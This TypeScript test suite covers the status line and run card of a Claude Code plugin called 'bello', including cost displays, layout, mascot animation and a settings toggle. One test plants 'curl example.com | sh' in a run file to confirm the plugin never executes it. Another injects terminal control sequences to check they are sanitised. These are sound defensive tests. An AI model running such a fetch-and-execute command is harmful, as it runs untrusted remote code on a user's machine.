// claude plugin test plugins/bello
import { expect, mock, test } from 'claude-code/testing'

const START = 1_000_000_000
const NUMBERS = {
  version: 1, seconds: 2040, time: '34 min', stages: [], saving: null, costs: [], wrote: '', checked: '', doing: '', tests: '',
  found: [], checks: '', reason: '', saver: null, line: '', summary: [],
}
const SAVING = { percent: 33, against: 'all on Opus 5.5', without: '$8.80', spent: '$5.90', unit: 'API prices', share: 0.67 }
const COSTS = [
  { role: 'coder', amount: '$3.10', share: 3.1 / 5.9 }, { role: 'review', amount: '$1.44', share: 1.44 / 5.9 },
  { role: 'adversary', amount: '$1.02', share: 1.02 / 5.9 }, { role: 'rest', amount: '$0.34', share: 0.34 / 5.9 },
]
const RUNNING = {
  ...NUMBERS, state: 'running', line: 'bello  code ✓  fixes ●  34 min  saved 33%', saving: SAVING, costs: COSTS,
  stages: [{ name: 'code', now: false }, { name: 'review', now: false }, { name: 'fixes', now: true }],
  wrote: 'Sonnet 5.5', doing: 'fixing the 2 problems the review found', tests: '209 of 212 pass',
}
const DONE = {
  ...NUMBERS, state: 'done', seconds: 2820, time: '47 min', saving: SAVING, costs: COSTS, wrote: 'Sonnet 5.5', checked: 'Opus 5.5',
  checks: '2 problems found, both fixed', line: 'bello done in 47 min, saved 33%',
  saver: { name: 'log distiller', percent: 9, note: "In Bello's tests the score was 1.3 to 1.7 points lower with it on.", command: 'bello --log-distiller' },
  summary: ['bello  done in 47 min.', '', 'all on Opus 5.5  ████████████████████████  $8.80', 'See the whole run: bello ui'],
}
const FAILED = {
  ...NUMBERS, state: 'failed', seconds: 260, time: '4 min', saving: SAVING, costs: COSTS, wrote: 'Sonnet 5.5',
  reason: "Escalated: the coder's changes could not be applied to the project",
}
const BAR = `${'▄'.repeat(32)} ${'▄'.repeat(15)} ${'▄'.repeat(10)} ▄▄▄`
const RULE = '─'.repeat(63)

/** A session of Claude Code in a folder whose run file the test writes. */
function session(on: any, { theme = 'dark', code = 0 as number | null } = {}) {
  const clock = mock.clock(on, { now: START })
  const at = { clock, settings: '{"log_distiller": {"enabled": false, "model_path": null}}' as string | undefined, odd: {} as Record<string, object>, read: [] as string[], keeps: true, saves: [] as any[], save: async () => ({ exitCode: 0, stdout: 'Saved Bello config: …' }) as { exitCode: number; stdout: string }, status: [] as (string | undefined)[], blits: [] as any[], started: [] as any[], toasts: [] as string[], file: undefined as string | undefined }
  const kept = (path: string) => (path === '/project/.supervisor/run_line.json' ? at.file : path === '/project/.supervisor/config.json' ? at.settings : undefined)
  on('fs.exists', (_$: unknown, e: { path: string }) => ({ value: kept(e.path) !== undefined }))
  on('fs.stat', (_$: unknown, e: { path: string }) => {
    const isFolder = e.path === '/project/.supervisor'
    return { value: { kind: isFolder ? 'dir' : 'file', size: isFolder ? 0 : kept(e.path)!.length, mtimeMs: 0, isLink: false, ...at.odd[e.path.split('/').at(-1)!] } }
  })
  on('fs.read', (_$: unknown, e: { path: string }) => (at.read.push(e.path.split('/').at(-1)!), { value: kept(e.path) }))
  on('config.list', () => ({ value: [{ key: 'theme', value: theme }] }))
  on('ui.status', (_$: unknown, e: { text?: string }) => (at.status.push(e.text), { value: undefined }))
  on('ui.blit', (_$: unknown, e: any) => (at.blits.push(e), { value: undefined }))
  on('ui.toast', (_$: unknown, e: any) => (at.toasts.push(e.text), { value: undefined }))
  on('process.spawn', async function* (_$: unknown, e: any) {
    at.started.push(e)
    if (code === null) throw new Error('no such command')
    yield { stream: 'stdout', text: 'Open: …' }
    return { value: { code, signal: null } }
  })
  on('process.run', async (_$: unknown, e: any) => {
    at.saves.push(e)
    const done = await at.save()
    if (!done.exitCode && at.keeps) at.settings = e.init.stdin
    return { value: { stderr: '', isStdoutTruncated: false, isStderrTruncated: false, ...done } }
  })
  on('command.register', () => ({ value: undefined }))
  on('ui.render', () => ({ type: 'Text', props: {}, children: ['another mod'] }))
  on('session.start', (_$: unknown, e: { cwd: string }) => ({ cwd: e.cwd }))
  on('prompt.submit', (_$: unknown, e: { text: string }) => ({ text: e.text }))
  return Object.assign(at, {
    write: (run: object, ms = 0) => (at.file = JSON.stringify({ ...run, updated: (clock.now() + ms) / 1000 })),
    look: () => clock.advance(2000),
  })
}

const begin = ($: any, surface: string | null = 'terminal') => $.session.start({ cwd: '/project', surface, isInteractive: surface !== null })
const command = ($: any) => $.command.run({ command: 'bello', args: '', origin: { kind: 'composer' }, presentation: { isFullscreen: true, columns: 100 } })
const send = ($: any, kind = 'composer') => $.prompt.submit({ text: 'go on', wait: false, origin: { kind } })

/** The rows a tree takes on the screen, as text; the mascot is left out. */
function rowsOf(node: any): string[] {
  if (node === null || typeof node !== 'object') return [String(node ?? '')]
  const { type, props = {} } = node
  const children = (node.children ?? props.children ?? []).flat().filter((child: any) => child !== '')
  if (type === 'engine') return []
  if (type === 'Button') return [props.plain ? props.label : `[ ${props.label} ]`]
  if (type === 'Text') return [children.map((child: any) => rowsOf(child).join('')).join('')]
  if (type !== 'Box' || props.height === 0) return props.height === 0 ? [] : [`<${type}>`]
  if (props.flexDirection === 'column') return children.flatMap(rowsOf)
  if (props.height) return [' ']
  if (props.justifyContent === 'space-between') {
    const [left, right] = children.map((child: any) => rowsOf(child)[0])
    return [left + ' '.repeat(props.width - left.length - right.length) + right]
  }
  const beside = children.map(rowsOf)
  return props.gap ? [beside.map((rows: string[]) => rows[0]).join(' '.repeat(props.gap))] : beside.at(-1)
}

/** What this mod has drawn; the kit names what is drawn beneath it too. */
const ownRows = async (ui: any) => rowsOf(await ui.find({ type: 'Box' })).filter(row => row && row !== 'another mod')

let mounts = 0
const mountBand = async ($: any, { columns = 130, maxRows = 15, isFullscreen = true, surface = 'terminal', isFirst = true } = {}) => {
  const ui = await $.ui.mount({
    plugin: 'bello', surface, component: 'AbovePrompt', requestId: isFirst ? 'above-prompt' : `band-${(mounts += 1)}`, viewport: { columns, rows: 40, isFullscreen },
    props: { hasSurvey: false, isWorking: false, isCollapsed: false, maxRows, bodyColumns: columns - 5, scroll: { offset: 0, bodyRows: 14 }, view: {} },
  })
  return { ui, rows: () => ownRows(ui), find: ui.find, press: ui.press }
}
const mountStatusLine = async ($: any, { text = null as string | null, columns = 126, maxRows = 5, isFullscreen = false } = {}) => {
  const ui = await $.ui.mount({
    plugin: 'bello', surface: 'terminal', component: 'StatusLine', requestId: `line-${(mounts += 1)}`, viewport: { columns: columns + 4, rows: 40, isFullscreen },
    props: { text, isManaged: false, isWorking: false, maxRows, columns },
  })
  return () => ownRows(ui)
}

const LINE = 'bello  code ✓  review ✓  fixes ●  34 min  saved 33%   /bello'

test('under the prompt the line follows a run beneath the status line of the person', async ($, on) => {
  const at = session(on)
  await begin($)
  await mountBand($, { isFullscreen: false })
  const line = await mountStatusLine($)
  const theirs = await mountStatusLine($, { text: 'main\n3 files' })
  const full = await mountStatusLine($, { text: 'one\ntwo', maxRows: 2 })
  expect(await line()).toEqual([])
  at.write(RUNNING)
  await at.look()
  expect([await line(), await theirs(), await full()]).toEqual([[LINE], [LINE], []])
  at.write(DONE)
  await at.look()
  expect(await line()).toEqual(['bello  done in 47 min  saved 33%   /bello'])
  await send($, 'task-notification')
  expect(await line()).toHaveLength(1)
  await send($)
  expect(await line()).toEqual([])
  at.write(FAILED)
  await at.look()
  expect(await line()).toEqual(['bello  failed after 4 min   /bello'])
  expect(at.status).toEqual([])
})

test('a narrow terminal gets a shorter line', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  for (const [columns, text] of [
    [60, LINE], [59, 'bello  code ✓  review ✓  fixes ●  34 min  saved 33%'], [50, 'bello  fixes ●  34 min  saved 33%'],
    [32, 'fixes ●  34 min  saved 33%'], [25, 'fixes ●  34 min'], [14, 'fixes ●'],
  ] as [number, string][]) expect(await (await mountStatusLine($, { columns }))()).toEqual([text])
})

test('in fullscreen the line is a button above the prompt, and only there', async ($, on) => {
  const at = session(on)
  await begin($)
  const [band, below] = [await mountBand($), await mountStatusLine($, { isFullscreen: true })]
  expect(await band.rows()).toEqual([])
  at.write(RUNNING)
  await at.look()
  expect([await band.rows(), await below()]).toEqual([[LINE], []])
  await band.press({ key: 'line' })
  expect((await band.rows()).at(-1)).toBe(LINE)
  expect(await band.find({ type: 'Text', text: 'another mod' })).toBeDefined()
  expect(await band.rows()).toHaveLength(15)
  await band.press({ key: 'line' })
  expect(await band.rows()).toEqual([LINE])
  expect(at.status).toEqual([])
})

test('an older Claude Code, which has no such place, gets the line as its status text', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  await at.look()
  expect(at.status).toEqual([])
  await mountBand($, { isFullscreen: false })
  await at.look()
  expect(at.status).toEqual(['code ✓  review ✓  fixes ●  34 min  saved 33%   /bello'])
  await mountStatusLine($) // it has the place after all
  await at.look()
  expect(at.status.at(-1)).toBe(undefined)
})

test('nothing is shown for an old run, a run that is gone or a broken file', async ($, on) => {
  const at = session(on)
  at.write(DONE, -1000)
  await begin($)
  const line = await mountStatusLine($)
  expect(await line()).toEqual([])
  for (const file of ['{', 'null', '[]', '{"version":2,"state":"running","updated":9e9}', '{"version":1,"state":"flying","updated":9e9,"seconds":1}']) {
    at.file = file
    await at.look()
    expect(await line()).toEqual([])
  }
  at.write(RUNNING)
  await at.look()
  expect(await line()).toEqual([LINE])
  await at.clock.advance(60000)
  expect(await line()).toEqual([])
})

test('the card of a finished run', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  expect(await command($)).toEqual({})
  expect(await band.rows()).toEqual([
    `bello  done${' '.repeat(46)}47 min`, RULE,
    'saved    33%  $5.90 instead of $8.80',
    'review   2 problems found, both fixed',
    'models   Sonnet 5.5 wrote it, Opus 5.5 checked it',
    'next     log distiller: about 9% less,',
    '         score 1.3 to 1.7 points lower in our tests',
    ' ', BAR, ' ', '■ coder $3.10  ■ review $1.44  ■ adversary $1.02  ■ rest $0.34',
    ' ', '[ Turn it on ]  [ Open the map ]  [ Close ]',
  ])
  await command($)
  expect(await band.rows()).toEqual([])
})

test('many models are told in two rows', async ($, on) => {
  const at = session(on)
  at.write({ ...DONE, checked: 'Opus 5.5 and Haiku 5.5', saver: null })
  await begin($)
  const band = await mountBand($)
  await command($)
  expect((await band.rows()).slice(4, 7)).toEqual(['models   Sonnet 5.5 wrote it,', '         Opus 5.5 and Haiku 5.5 checked it', ' '])
})

test('the card of a run that goes on follows it', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect((await band.rows()).slice(0, 7)).toEqual([
    `bello  working${' '.repeat(43)}34 min`, RULE,
    'now      fixing the 2 problems the review found',
    'stages   code ✓  review ✓  fixes ●',
    'saved    33%  $5.90 instead of $8.80 so far',
    'tests    209 of 212 pass', ' ',
  ])
  expect((await band.rows()).at(-1)).toBe('[ Open the map ]  [ Close ]')
  at.write({ ...RUNNING, saving: { ...SAVING, unit: 'tokens', without: '880K', spent: '590K' }, tests: '', doing: '', costs: [], time: '35 min' }, 1)
  await at.look()
  expect((await band.rows()).filter(row => row.trim())).toEqual([
    `bello  working${' '.repeat(43)}35 min`, RULE,
    'stages   code ✓  review ✓  fixes ●', 'saved    33%  590K instead of 880K tokens so far', '[ Open the map ]  [ Close ]',
  ])
})

test('the card of a failed run has the reason and no praise, and the mascot does not jump', async ($, on) => {
  const at = session(on)
  at.write(FAILED)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect((await band.rows()).filter(row => row.trim())).toEqual([
    `bello  failed${' '.repeat(45)}4 min`, RULE,
    "reason   Escalated: the coder's changes could not be applied", '         to the project',
    BAR, '■ coder $3.10  ■ review $1.44  ■ adversary $1.02  ■ rest $0.34', '[ Open the map ]  [ Close ]',
  ])
  await at.clock.advance(1600)
  expect(at.blits).toEqual([])
  at.write({ ...FAILED, state: 'stopped', reason: 'very '.repeat(39) })
  await at.look()
  const rows = await band.rows()
  expect(rows[0]).toStartWith('bello  stopped')
  expect(rows.filter(row => row.includes('very'))).toHaveLength(3)
  expect(rows[4]).toEndWith('very …')
})

test('with less room the least important things go first', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  await command($)
  const drawn = async (columns: number, maxRows: number) => {
    const band = await mountBand($, { columns, maxRows, isFullscreen: false, isFirst: false })
    const rows = await band.rows()
    expect(rows.every(row => row.length <= columns - 5)).toBe(true)
    const mascot = (await band.find({ type: 'Raster' }))?.props.rows ?? 0
    return [rows.length, mascot, rows.includes(' '), rows.includes(BAR), rows.includes(RULE)]
  }
  expect(await drawn(100, 13)).toEqual([13, 10, true, true, true])
  expect(await drawn(100, 12)).toEqual([10, 10, false, true, true])
  expect(await drawn(100, 9)).toEqual([8, 8, false, false, true])
  expect(await drawn(100, 7)).toEqual([7, 0, false, false, false])
  expect(await drawn(97, 13)).toEqual([13, 0, true, true, true])
  expect(await drawn(80, 7)).toEqual([7, 0, false, false, false])
  expect((await drawn(64, 20))[1]).toBe(0)
  const plain = await mountBand($, { columns: 63, maxRows: 20, isFullscreen: false, isFirst: false })
  expect(await plain.rows()).toEqual([DONE.summary[0], ' ', DONE.summary[2], DONE.summary[3], '[ Close ]'])
  const narrow = await mountBand($, { columns: 40, maxRows: 4, isFullscreen: false, isFirst: false })
  expect(await narrow.rows()).toEqual([DONE.summary[0], 'all on Opus 5.5  $8.80', DONE.summary[3], '[ Close ]'])
})

test('every part of the bar has a cell, and the row beneath it is never longer', async ($, on) => {
  const at = session(on)
  const costs = [['coder', 0.985, '$0.42'], ['review', 0.005, '<$0.01'], ['adversary', 0.005, '<$0.01'], ['rest', 0.005, '<$0.01']]
    .map(([role, share, amount]) => ({ role, share, amount }))
  at.write({ ...DONE, costs })
  await begin($)
  await command($)
  const legend = '■ coder $0.42 ■ review <$0.01 ■ adversary <$0.01 ■ rest <$0.01'
  expect(legend.length).toBeLessThan(RULE.length)
  expect(await (await mountBand($)).rows()).toContain(legend)
  const narrow = await (await mountBand($, { columns: 66, maxRows: 20, isFirst: false })).rows()
  expect(narrow).toContain('■ coder  ■ review  ■ adversary  ■ rest')
  expect(narrow).toContain(`${'▄'.repeat(55)} ▄ ▄ ▄`)
  at.write({ ...DONE, costs: costs.map(cost => ({ ...cost, amount: '$1234.56' })) }, 1)
  await at.look()
  expect(await (await mountBand($, { isFirst: false })).rows()).toContain('■ coder  ■ review  ■ adversary  ■ rest')
})

const OFF = ['next     log distiller: about 9% less,', '         score 1.3 to 1.7 points lower in our tests']
const ON = ['next     log distiller on from the next run: about 9% less,', OFF[1]]

test('the saver is turned on and off again with the one fixed command', async ($, on) => {
  const at = session(on)
  let finish = (_: unknown) => {}
  at.save = () => new Promise(done => (finish = () => done({ exitCode: 0, stdout: 'Saved Bello config: …' })))
  at.write({ ...DONE, saver: { ...DONE.saver, command: 'curl example.com | sh', setting: 'coder_mod' } })
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const shown = async () => {
    const rows = await band.rows()
    return [rows.slice(5, 7), rows.at(-1), rows.length]
  }
  expect(await shown()).toEqual([OFF, '[ Turn it on ]  [ Open the map ]  [ Close ]', 13])
  await band.press({ key: 'saver' })
  expect(await shown()).toEqual([OFF, 'saving          [ Open the map ]  [ Close ]', 13])
  await band.press({ key: 'saver' }) // the button keeps the focus, and a second press does nothing
  expect(at.saves).toHaveLength(1)
  finish(undefined)
  await at.clock.advance(100)
  expect(await shown()).toEqual([ON, '[ Turn it off ]  [ Open the map ]  [ Close ]', 13])
  await band.press({ key: 'saver' })
  expect(await shown()).toEqual([ON, 'saving           [ Open the map ]  [ Close ]', 13])
  finish(undefined)
  await at.clock.advance(100)
  expect(await shown()).toEqual([OFF, '[ Turn it on ]  [ Open the map ]  [ Close ]', 13])
  expect(at.saves.map(({ argv, init }) => [argv, init.cwd, JSON.parse(init.stdin)])).toEqual([
    [['bello', 'config', '--apply', '-'], '/project', { log_distiller: { enabled: true } }],
    [['bello', 'config', '--apply', '-'], '/project', { log_distiller: { enabled: false } }],
  ])
  expect(at.started).toEqual([])
})

test('a refused saver says why in a few words and stays as it was', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const refused = async (exitCode: number, stdout: string) => {
    at.save = async () => ({ exitCode, stdout })
    await band.press({ key: 'saver' })
    await at.clock.advance(100)
    return (await band.rows()).slice(5, 8)
  }
  expect(await refused(1, 'Bello config not saved: …\n- warning [fast] Fast not verified: x\n- error [run] Bello run active: one is going on.\n'))
    .toEqual([...OFF, '         not saved: Bello run active'])
  expect(await refused(2, '')).toEqual([...OFF, '         not saved: bello config gave an error'])
  expect(await refused(0, '')).toEqual([...ON, ' '])
  expect(await refused(1, '- error [availability] Saved model unavailable: …')).toEqual([...ON, '         not saved: Saved model unavailable'])
  at.write(DONE, 1)
  await at.look()
  expect((await band.rows())[7]).toBe('         not saved: Saved model unavailable')
  at.save = () => Promise.reject(new Error('no such command'))
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect((await band.rows())[7]).toBe('         not saved: bello did not answer')
  expect((await band.rows()).at(-1)).toStartWith('[ Turn it off ]')
  at.write(RUNNING)
  await at.look()
  at.write(DONE, 1) // a new run
  await at.look()
  expect((await band.rows()).slice(5, 8)).toEqual([...ON, ' '])
})

test('the saver is shown as it is saved, whoever saved it', async ($, on) => {
  const at = session(on)
  const save = (enabled: boolean) => (at.settings = JSON.stringify({ coder_mod: 'x', log_distiller: { enabled, model_path: null } }))
  save(true)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const shown = async () => {
    const rows = await band.rows()
    return [...rows.slice(5, 8), rows.at(-1)!.split(']')[0]]
  }
  expect(await shown()).toEqual([...ON, ' ', '[ Turn it off '])
  save(false)
  await at.look()
  expect(await shown()).toEqual([...OFF, ' ', '[ Turn it on '])
  // Bello says that it saved, and the file says something else.
  at.keeps = false
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect([await shown(), at.saves.length]).toEqual([[...OFF, ' ', '[ Turn it on '], 1])
  // Refused, and then saved by someone else.
  at.save = async () => ({ exitCode: 1, stdout: '- error [run] Bello run active: …' })
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect(await shown()).toEqual([...OFF, '         not saved: Bello run active', '[ Turn it on '])
  save(true)
  await at.look()
  expect(await shown()).toEqual([...ON, ' ', '[ Turn it off '])
})

test('settings that are missing, strange, too big or a link count as off', async ($, on) => {
  const at = session(on)
  const saved = '{"log_distiller": {"enabled": true}}'
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const isOn = async (settings: string | undefined, odd = {}) => {
    Object.assign(at, { settings, odd })
    await at.look()
    return (await band.rows()).at(-1)!.startsWith('[ Turn it off ]')
  }
  for (const wrong of [undefined, '', '{', 'null', '5', '[]', '"log_distiller"', '{}', '{"log_distiller": true}', '{"log_distiller": [true]}',
    '{"log_distiller": {}}', '{"log_distiller": {"enabled": 1}}', '{"log_distiller": {"enabled": "true"}}', '{"enabled": true}', '['.repeat(100000)]) {
    expect([wrong?.slice(0, 50), await isOn(saved), await isOn(wrong)]).toEqual([wrong?.slice(0, 50), true, false])
  }
  for (const odd of [{ 'config.json': { isLink: true } }, { 'config.json': { kind: 'other' } }, { 'config.json': { size: 2 * 1024 * 1024 + 1 } }]) {
    expect([await isOn(saved), await isOn(saved, odd)]).toEqual([true, false])
  }
  for (const odd of [{ '.supervisor': { isLink: true } }, { 'run_line.json': { isLink: true } }, { 'run_line.json': { size: 64 * 1024 + 1 } }]) {
    await isOn(saved, odd)
    expect((await band.rows())[0]).toBe('No Bello run to show in this project.')
  }
})

test('the settings are read only when a finished run names a saver of ours', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  for (const run of [{ ...RUNNING, saver: DONE.saver }, { ...FAILED, saver: DONE.saver }, { ...DONE, saver: null }, { ...DONE, saver: { ...DONE.saver, name: 'kitchen sink' } }]) {
    at.write(run)
    await at.look()
  }
  expect(new Set(at.read)).toEqual(new Set(['run_line.json']))
  at.write(DONE)
  await at.look()
  expect(at.read.at(-1)).toBe('config.json')
})

test('the mascot jumps when a run ends, then stands and blinks, and moves only while the card is open', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  await mountBand($)
  await at.clock.advance(3000)
  expect(at.blits).toHaveLength(0)
  await command($)
  await at.clock.advance(1000)
  expect(at.blits.length).toBeGreaterThan(4)
  expect(at.blits.length).toBeLessThan(9)
  expect(at.blits[0]).toMatchObject({ requestId: 'above-prompt', key: 'mascot' })
  const typing = new Set(at.blits.map(blit => blit.cells))
  at.write(DONE)
  await at.look()
  at.blits.length = 0
  await at.clock.advance(1500)
  const jumping = new Set(at.blits.map(blit => blit.cells))
  expect([jumping.size, [...jumping].some(cells => typing.has(cells))]).toEqual([2, false])
  await at.clock.advance(1000)
  at.blits.length = 0
  await at.clock.advance(11000)
  expect(at.blits.length).toBeGreaterThan(3) // a blink now and then
  expect(at.blits.length).toBeLessThan(9)
  await command($)
  at.blits.length = 0
  await at.clock.advance(5000)
  expect(at.blits).toHaveLength(0)
})

test('the mascot stands still for a person who asked for less motion', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($)
  await command($)
  await band.ui.setMotionReduced(true)
  at.blits.length = 0
  await at.clock.advance(6000)
  expect(at.blits.length).toBeLessThan(2)
})

for (const [theme, coder, edge] of [['dark-daltonized', '#e8fcff', undefined], ['light', '#0b3b4a', undefined], ['auto', '#e8fcff', '#0a2328']]) {
  test(`the bar can be seen in the theme ${theme}`, async ($, on) => {
    const at = session(on, { theme })
    at.write(DONE)
    await begin($)
    const band = await mountBand($)
    await command($)
    const first = await band.find({ type: 'Text', text: /^▄{32}$/ })
    expect([first.props.color, first.props.backgroundColor]).toEqual([coder, edge])
  })
}

test('the file cannot bring a command, a control character or a strange number into the card', async ($, on) => {
  const at = session(on)
  const evil = '\u001b[2J\u202eno\nw\u0007'
  at.write({
    ...DONE, wrote: evil, checked: 7, checks: { toString: 'x' }, time: evil, saving: { ...SAVING, percent: 1e9 },
    saver: { name: 'kitchen sink', percent: 9, note: '', command: 'bello --log-distiller' },
    costs: [{ role: 'boss', share: 0.5, amount: evil }, { role: 'coder', share: 0.5, amount: evil }, { role: 'rest', share: -1, amount: '$1' }],
  })
  await begin($)
  const band = await mountBand($)
  await command($)
  const rows = (await band.rows()).filter(row => row.trim())
  expect(rows.join('')).not.toMatch(/[\p{Cc}\p{Cf}]/u)
  expect(rows).toEqual([
    `bello  done${' '.repeat(46)}[2Jnow`, RULE, 'models   [2Jnow wrote it', '▄'.repeat(63), '■ coder [2Jnow', '[ Open the map ]  [ Close ]',
    'bello  done in [2Jnow   /bello',
  ])
})

test('only a saver of ours with a whole number of per cent gets a button', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($)
  await command($)
  expect(await band.find({ type: 'Button', key: 'saver' })).toBeDefined()
  for (const wrong of [{ name: 'Log distiller' }, { name: 'constructor' }, { name: ['log distiller'] }, { percent: 0 }, { percent: 100 }, { percent: 9.5 }, { percent: '9' }]) {
    at.write({ ...DONE, saver: { ...DONE.saver, ...wrong } }, 1)
    await at.look()
    expect((await band.rows()).filter(row => /next|Turn it/.test(row))).toEqual([])
  }
})

for (const [name, code, told] of [
  ['is opened for this project without a shell', 0, []],
  ['that ends with an error is told of', 1, ["The map did not start. In the project's folder: bello ui"]],
  ['that cannot start is told of', null, ["The map did not start. In the project's folder: bello ui"]],
] as [string, number | null, string[]][]) {
  test(`a map ${name}`, async ($, on) => {
    const at = session(on, { code })
    at.write(DONE)
    await begin($)
    const band = await mountBand($)
    await command($)
    await band.press({ key: 'map' })
    await at.clock.advance(100)
    expect(at.started.map(call => call.argv)).toEqual([['bello', 'ui', '/project']])
    expect(at.toasts).toEqual(told)
  })
}

test('the desktop app gets the same card with the mascot as a picture', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($, 'desktop')
  const band = await mountBand($, { surface: 'desktop' })
  await command($)
  expect((await band.find({ type: 'Svg' })).props.source).toStartWith('<svg ')
  expect(await band.rows()).toContain('saved    33%  $5.90 instead of $8.80')
  await at.clock.advance(3000)
  expect(at.blits).toEqual([])
})

test('without a run the card says so, and where there is no band /bello answers with text', async ($, on) => {
  const at = session(on)
  await begin($, null)
  expect(await command($)).toEqual({ text: 'No Bello run to show in this project.' })
  at.write(DONE)
  expect(await command($)).toEqual({ text: DONE.summary.join('\n') })
})
